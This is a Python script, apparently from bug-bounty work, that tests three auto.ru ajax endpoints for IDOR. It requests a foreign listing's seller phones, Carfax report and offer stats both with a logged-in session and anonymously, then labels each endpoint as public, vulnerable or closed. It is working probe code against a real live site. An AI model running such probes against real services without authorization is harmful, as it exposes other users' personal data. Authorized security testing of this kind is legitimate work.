#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""anon_compare.py — решающая проверка IDOR: сравнить ответ с сессией и БЕЗ сессии.

Если анонимный запрос отдаёт те же данные — это ПУБЛИЧНЫЕ данные, не уязвимость.
Уязвимость только если данные недоступны анониму, но доступны чужому пользователю.
"""
import json, os, sys

TOOLS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "_tools")
sys.path.insert(0, TOOLS)
from au_client import Client, load_env
import requests

FOREIGN = sys.argv[1] if len(sys.argv) > 1 else "1132178624-a18b7521"

CASES = [
    ("getOfferPhones", "desktop-lk/getOfferPhones/",
     {"offerIdHash": FOREIGN, "category": "cars"}),
    ("getCarfaxOfferReportRaw", "desktop-lk/getCarfaxOfferReportRaw/",
     {"offer_id": FOREIGN, "category": "cars"}),
    ("getUserOfferStats", "desktop-lk/getUserOfferStats/",
     {"offerId": FOREIGN, "category": "cars"}),
]


def call(anon, method, body):
    if anon:
        # без единой cookie
        env = load_env()
        url = "https://auto.ru/-/ajax/" + method.lstrip("/")
        h = {
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
            "Accept": "*/*",
            "Content-Type": "application/json",
            "Origin": "https://auto.ru",
            "Referer": "https://auto.ru/",
            "X-Requested-With": "XMLHttpRequest",
            "X-Client-App-Version": "1593.0.ac566965",
        }
        if ":" in env.get("BB_HEADER", ""):
            k, v = env["BB_HEADER"].split(":", 1)
            h[k.strip()] = v.strip()
        return requests.post(url, data=json.dumps(body), headers=h, timeout=30)
    c = Client("ACC1", verbose=False)
    return c.post(method, body)


def brief(r):
    try:
        d = r.json()
    except Exception:
        return f"не JSON: {r.text[:120]}"
    if not isinstance(d, dict):
        return str(d)[:160]
    st = d.get("status") or d.get("error") or ""
    extra = ""
    if "phones" in d:
        extra = f" phones={len(d.get('phones') or [])} alias={d.get('seller_alias')}"
    if "report" in d:
        hdr = (d["report"] or {}).get("header") or {}
        extra = f" report_title={hdr.get('title')}"
    if "items" in d:
        extra = f" items={len(d.get('items') or [])}"
    return f"status={st}{extra}"


print(f"чужое объявление: {FOREIGN}\n")
print(f"{'метод':26} {'С СЕССИЕЙ ACC1':40} {'АНОНИМ':40} вердикт")
print("-" * 120)

for name, method, body in CASES:
    ra = call(False, method, body)
    rb = call(True, method, body)
    sa = brief(ra)
    sb = brief(rb)
    auth_has = "SUCCESS" in sa
    anon_has = "SUCCESS" in sb
    if auth_has and anon_has:
        verdict = "ПУБЛИЧНО (не уязвимость)"
    elif auth_has and not anon_has:
        verdict = "!! IDOR (только авторизованным)"
    elif not auth_has and not anon_has:
        verdict = "закрыто"
    else:
        verdict = "странно (аноним видит больше)"
    print(f"{name:26} {sa[:38]:40} {sb[:38]:40} {verdict}")